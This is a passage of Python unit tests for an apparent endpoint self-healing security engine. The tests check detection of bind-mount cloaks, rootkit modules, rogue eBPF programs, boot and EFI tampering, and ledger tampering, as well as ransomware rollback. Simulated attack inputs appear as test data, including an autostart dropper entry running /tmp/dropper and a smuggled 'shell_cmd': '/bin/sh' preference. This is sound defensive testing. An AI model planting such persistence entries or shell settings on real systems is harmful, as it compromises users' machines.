            f"101 22 0:45 / {cloak_mp} ro - tmpfs tmpfs rw\n",
            encoding="utf-8",
        )
        self.healer.capture_baseline(label="clean_with_preexisting_cloak", sign_key=b"k")
        rep = self.healer.heal("inc-r2-f4")
        self.assertIn(cloak_mp, rep.bind_mounts_flagged)

        # Verifier WITH persist_healer must refuse VERIFIED_CLEAN -> ESCALATE_M5
        ver = PostHealVerifier(
            proc_root=self.root / "empty_proc",
            boot_root=self.root / "empty_boot",
            bpf_root=self.root / "empty_bpf",
            mountinfo_path=self.mountinfo,
            persist_healer=self.healer,
        )
        vrep = ver.verify("inc-r2-f4")
        self.assertEqual(vrep.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertTrue(any(f.code == "BIND_MOUNT_CLOAK" for f in vrep.findings))

        # Verifier WITHOUT persist_healer must ALSO catch bind-mount cloak directly!
        ver_direct = PostHealVerifier(
            proc_root=self.root / "empty_proc",
            boot_root=self.root / "empty_boot",
            bpf_root=self.root / "empty_bpf",
            mountinfo_path=self.mountinfo,
            persist_healer=None,
        )
        vrep_direct = ver_direct.verify("inc-r2-f4-direct")
        self.assertEqual(vrep_direct.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertTrue(any(f.code == "BIND_MOUNT_CLOAK" for f in vrep_direct.findings))

    def test_r2_f5_baseline_manifest_whitespace_byte_tamper_detected(self) -> None:
        self.assertTrue(self.healer.verify_baseline_integrity())
        mpath = self.root / "baseline" / "baseline_manifest.json"
        # Append trailing whitespace "\n " — semantically identical JSON, raw bytes mutated!
        mpath.write_bytes(mpath.read_bytes() + b"\n ")
        self.assertFalse(self.healer.verify_baseline_integrity())

        rep = self.healer.heal("inc-r2-f5")
        self.assertIn("BASELINE_POISONED", rep.failed_targets.values())

        ver = PostHealVerifier(
            proc_root=self.root / "empty_proc",
            boot_root=self.root / "empty_boot",
            bpf_root=self.root / "empty_bpf",
            mountinfo_path=self.mountinfo,
            persist_healer=self.healer,
        )
        vrep = ver.verify("inc-r2-f5")
        self.assertEqual(vrep.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertTrue(any(f.code == "BASELINE_POISONED" for f in vrep.findings))


class TestPostHealVerifier(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory(prefix="hi_verify_test_")
        self.root = Path(self.tmp.name)
        self.boot = self.root / "boot"
        (self.boot / "efi" / "EFI" / "ubuntu").mkdir(parents=True)
        (self.boot / "vmlinuz-7.2").write_bytes(b"CLEAN_KERNEL_IMAGE")
        (self.boot / "initrd.img-7.2").write_bytes(b"CLEAN_INITRAMFS_IMAGE")
        (self.boot / "efi" / "EFI" / "ubuntu" / "grubx64.efi").write_bytes(b"CLEAN_GRUB_EFI")
        self.bpf = self.root / "bpf"
        self.bpf.mkdir()
        self.proc = self.root / "proc"
        self.proc.mkdir()

        self.verifier = PostHealVerifier(
            proc_root=self.proc,
            boot_root=self.boot,
            bpf_root=self.bpf,
            lkm_allowlist={"ext4", "overlay"},
        )
        self.verifier.capture_clean_attestation()

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_clean_and_all_l3_l4_escalations(self) -> None:
        # 1. Clean state -> VERIFIED_CLEAN
        rep = self.verifier.verify("inc-clean")
        self.assertEqual(rep.verdict, VerifyVerdict.VERIFIED_CLEAN)

        # 2. Hidden PID cross-view -> ESCALATE_M5 (L3)
        rep_pid = self.verifier.verify("inc-hpid", observed_scheduler_pids={7777})
        self.assertEqual(rep_pid.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertEqual(rep_pid.effective_trust_level, TrustLevel.L3)
        self.assertTrue(any(f.code == "HIDDEN_PID_CROSSVIEW" for f in rep_pid.findings))

        # 3. Unauthorized eBPF program + pinned BPF -> ESCALATE_M5 (L3)
        (self.bpf / "rogue_hide_prog").write_bytes(b"bpf")
        rep_bpf = self.verifier.verify(
            "inc-bpf",
            bpf_progs_snapshot=[{"name": "rogue_kprobe", "type": "kprobe", "owner": "unknown"}],
        )
        self.assertEqual(rep_bpf.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertTrue(any(f.code == "UNAUTHORIZED_BPF" for f in rep_bpf.findings))
        (self.bpf / "rogue_hide_prog").unlink()

        # 4. LKM cross-view mismatch & unauthorized LKM -> ESCALATE_M5 (L3)
        rep_lkm = self.verifier.verify(
            "inc-lkm",
            lkm_proc_modules={"ext4"},
            lkm_sys_modules={"ext4", "diamorphine"},
        )
        self.assertEqual(rep_lkm.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertTrue(any(f.code == "UNAUTHORIZED_LKM" for f in rep_lkm.findings))

        # 5. Package binary tamper (L2 residual) vs Verifier DB tamper (L3)
        rep_pkg = self.verifier.verify(
            "inc-pkg", pkg_integrity_results={"/usr/bin/ls": "tampered"}, verifier_db_ok=True
        )
        self.assertEqual(rep_pkg.verdict, VerifyVerdict.RESIDUAL_DETECTED)
        rep_db = self.verifier.verify("inc-db", verifier_db_ok=False)
        self.assertEqual(rep_db.verdict, VerifyVerdict.ESCALATE_M5)

        # 6. 1-byte /boot/initrd.img tamper -> ESCALATE_M5 (L3)
        (self.boot / "initrd.img-7.2").write_bytes(b"CLEAN_INITRAMFS_IMAGX")
        rep_boot = self.verifier.verify("inc-boot")
        self.assertEqual(rep_boot.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertEqual(rep_boot.effective_trust_level, TrustLevel.L3)
        self.assertTrue(any(f.code == "BOOT_TAMPER" for f in rep_boot.findings))

        # 7. 1-byte /boot/efi tamper -> ESCALATE_M5 (L4)
        (self.boot / "efi" / "EFI" / "ubuntu" / "grubx64.efi").write_bytes(b"CLEAN_GRUB_EFX")
        rep_efi = self.verifier.verify("inc-efi")
        self.assertEqual(rep_efi.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertEqual(rep_efi.effective_trust_level, TrustLevel.L4)
        self.assertTrue(any(f.code == "BOOT_EFI_TAMPER" for f in rep_efi.findings))

    def test_r2_f3_pkg_integrity_fail_closed_zero_fcr(self) -> None:
        # Clean statuses pass
        rep_ok = self.verifier.verify(
            "inc-pkg-ok",
            pkg_integrity_results={
                "/usr/bin/sudo": "ok",
                "/usr/bin/ls": "clean",
                "/usr/bin/cat": "verified",
                "/usr/bin/id": "unchanged",
            },
        )
        self.assertEqual(rep_ok.verdict, VerifyVerdict.VERIFIED_CLEAN)

        # Core critical binary with arbitrary failure string -> ESCALATE_M5 (never clean!)
        rep_sudo = self.verifier.verify(
            "inc-pkg-sudo",
            pkg_integrity_results={"/usr/bin/sudo": "tampered_sha256_mismatch"},
        )
        self.assertEqual(rep_sudo.verdict, VerifyVerdict.ESCALATE_M5)
        self.assertEqual(rep_sudo.effective_trust_level, TrustLevel.L3)
        self.assertTrue(any(f.code == "PKG_BINARY_TAMPER" for f in rep_sudo.findings))

        # Arbitrary unknown non-clean string on regular binary -> RESIDUAL_DETECTED (never clean!)
        rep_unk = self.verifier.verify(
            "inc-pkg-unk",
            pkg_integrity_results={"/usr/bin/cat": "unexpected_bad_digest_value"},
        )
        self.assertEqual(rep_unk.verdict, VerifyVerdict.RESIDUAL_DETECTED)
        self.assertTrue(any(f.code == "PKG_BINARY_TAMPER" for f in rep_unk.findings))


class TestImmuneEngineIntegration(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory(prefix="hi_engine_test_")
        self.root = Path(self.tmp.name)
        self.home = self.root / "home"
        self.sys = self.root / "sys"
        self.docs = self.home / "Documents"
        self.boot = self.root / "boot"
        self.bpf = self.root / "bpf"
        for d in (
            self.docs,
            self.home / ".config" / "autostart",
            self.sys / "etc",
            self.boot,
            self.bpf,
        ):
            d.mkdir(parents=True)
        (self.home / ".bashrc").write_text("# base\n", encoding="utf-8")
        (self.boot / "vmlinuz").write_bytes(b"KERNEL")

        self.prefs = {
            "watch_processes": True,
            "immune_heal": True,
            "immune_mode": "graduated",
            "immune_shadow_mb": 512,
        }
        self.engine = ImmuneEngine(
            state_dir=self.root / "state",
            home_root=self.home,
            sys_root=self.sys,
            protected_roots=[self.docs],
            boot_root=self.boot,
            bpf_root=self.bpf,
            preferences=self.prefs,
            shadow_quota_bytes=4 * 1024 * 1024,
        )
        self.engine.persist.capture_baseline()
        self.engine.verifier.capture_clean_attestation()

    def tearDown(self) -> None:
        self.engine.close()
        self.tmp.cleanup()

    def test_fail_closed_preferences(self) -> None:
        self.assertFalse(self.engine.authorize_preferences(None))
        self.assertFalse(self.engine.authorize_preferences({}))
        self.assertFalse(self.engine.authorize_preferences({"immune_heal": True}))
        self.assertFalse(
            self.engine.authorize_preferences(
                {"watch_processes": True, "immune_heal": True, "shell_cmd": "/bin/sh"}
            )
        )
        self.assertFalse(
            self.engine.authorize_preferences(
                {"watch_processes": True, "immune_heal": True, "immune_mode": "observe"}
            )
        )
        self.assertTrue(self.engine.authorize_preferences(self.prefs))

    def test_end_to_end_l1_heal_verify_ledger_and_undo(self) -> None:
        doc = self.docs / "thesis.txt"
        doc.write_bytes(b"My PhD Thesis Chapter 1\n")
        self.engine.shadow.snapshot_existing_baseline(self.docs)

        # Checkpoint behavioral baseline before attack
        self.engine.checkpoint_behavioral_baseline({"version": 1, "profiles": {"safe": True}})

        proc = _spawn_sleeper(30.0)
        try:
            lineage = f"pid:{proc.pid}"
            self.engine.shadow.record_pre_write(doc, lineage, proc.pid)
            doc.write_bytes(b"RANSOM_ENCRYPTED_BYTES")
            (self.home / ".config" / "autostart" / "dropper.desktop").write_text(
                "[Desktop Entry]\nExec=/tmp/dropper\n", encoding="utf-8"
            )

            sig = ThreatSignal(
                incident_id="inc-e2e-01",
                lineage_id=lineage,
                pids=(proc.pid,),
                score=0.95,
                corroborated=True,
                detector_sources=("hearth-probe", "canary"),
                trust_hint=TrustLevel.L1,
                canary_tripped=True,
            )
            rep = self.engine.handle_signal(sig)
            self.assertEqual(rep.status, HealStatus.HEALED_VERIFIED)
            self.assertEqual(rep.final_response, ResponseLevel.M4)
            self.assertEqual(doc.read_bytes(), b"My PhD Thesis Chapter 1\n")
            self.assertFalse((self.home / ".config" / "autostart" / "dropper.desktop").exists())
            self.assertGreaterEqual(len(rep.proof_ids), 2)

            # AuditLedger chain intact!
            chain = self.engine.ledger.verify_chain()
            self.assertTrue(chain["ok"])
            self.assertGreater(chain["count"], 0)

            # 1-click Undo reverses both file and persistence heal cleanly
            receipt = self.engine.undo_incident("inc-e2e-01", actor="user")
            self.assertEqual(receipt.failed, {})
            self.assertEqual(receipt.restored_count, len(rep.proof_ids))
            self.assertEqual(doc.read_bytes(), b"RANSOM_ENCRYPTED_BYTES")
            self.assertTrue((self.home / ".config" / "autostart" / "dropper.desktop").exists())
        finally:
            _wait_reap(proc)

    def test_circuit_breaker_2_strike_and_l3_m5_escalation(self) -> None:
        # 2 FP undo strikes on distinct lineages trip the breaker -> next M3 held at M2!
        self.assertFalse(self.engine.circuit_breaker.record_false_positive_undo("lin-app-1"))
        self.assertTrue(self.engine.circuit_breaker.record_false_positive_undo("lin-app-2"))
        self.assertTrue(self.engine.circuit_breaker.is_open)

        proc = _spawn_sleeper(30.0)
        try:
            sig = ThreatSignal(
                incident_id="inc-cb-01",
                lineage_id="lin-app-3",
                pids=(proc.pid,),
                score=0.95,
                corroborated=True,
                detector_sources=("d1", "d2"),
            )
            rep = self.engine.handle_signal(sig)
            self.assertEqual(rep.status, HealStatus.CIRCUIT_BREAKER_HELD_M2)
            self.assertEqual(rep.final_response, ResponseLevel.M2)
            # Thaw works cleanly
            self.assertTrue(self.engine.thaw_incident("inc-cb-01"))
        finally:
            proc.kill()
            _wait_reap(proc)

        # Reset breaker, test L3 escalation manifest & monotonic latch
        self.engine.circuit_breaker.reset(actor="user")
        sig_l3 = ThreatSignal(
            incident_id="inc-l3-01",
            lineage_id="lin-kernel-rk",
            pids=(),
            score=0.99,
            corroborated=True,
            detector_sources=("ebpf-audit", "crossview"),
            trust_hint=TrustLevel.L3,
        )
        rep_l3 = self.engine.handle_signal(sig_l3)
        self.assertEqual(rep_l3.status, HealStatus.ESCALATED_M5)
        self.assertEqual(rep_l3.final_response, ResponseLevel.M5)
        self.assertIsNotNone(rep_l3.m5_manifest_path)

        mpath = Path(rep_l3.m5_manifest_path)
        self.assertTrue(mpath.exists())
        self.assertEqual(stat.S_IMODE(os.lstat(mpath).st_mode), 0o600)
        mdata = json.loads(mpath.read_text(encoding="ascii"))
        self.assertEqual(mdata["trust_level"], "L3")
        self.assertTrue(mdata["live_heal_prohibited"])
        self.assertEqual(mdata["recommended_action"], "hearthav_offline_rescue")
        stored_sha = mdata.pop("manifest_sha256")
        self.assertEqual(
            stored_sha, hashlib.sha256(canonical_json(mdata).encode("ascii")).hexdigest()
        )

        # Attempting to downgrade the latched L3 incident back to L0 MUST remain L3/M5!
        sig_downgrade = ThreatSignal(
            incident_id="inc-l3-01",
            lineage_id="lin-kernel-rk",
            pids=(),
            score=0.1,
            corroborated=False,
            detector_sources=("retry",),
            trust_hint=TrustLevel.L0,
        )
        rep_down = self.engine.handle_signal(sig_downgrade)
        self.assertEqual(rep_down.status, HealStatus.ESCALATED_M5)
        self.assertEqual(rep_down.trust_level, TrustLevel.L3)

    def test_audit_ledger_tamper_fails_closed_to_m5(self) -> None:
        self.engine.ledger.add("immune_verified", "immune", incident_id="inc-ok")
        self.assertTrue(self.engine.ledger.verify_chain()["ok"])

        # Tamper directly with SQLite row
        conn = sqlite3.connect(str(self.engine.ledger.db_path))
        conn.execute("UPDATE ledger_entries SET body = '{\"tampered\":true}' WHERE seq = 1")
        conn.commit()
        conn.close()

        self.assertFalse(self.engine.ledger.verify_chain()["ok"])
        sig = ThreatSignal(
            incident_id="inc-after-tamper",
            lineage_id="lin-x",
            pids=(),
            score=0.5,
            corroborated=False,
            detector_sources=("probe",),
        )
        rep = self.engine.handle_signal(sig)
        self.assertEqual(rep.status, HealStatus.ESCALATED_M5)


if __name__ == "__main__":
    unittest.main()
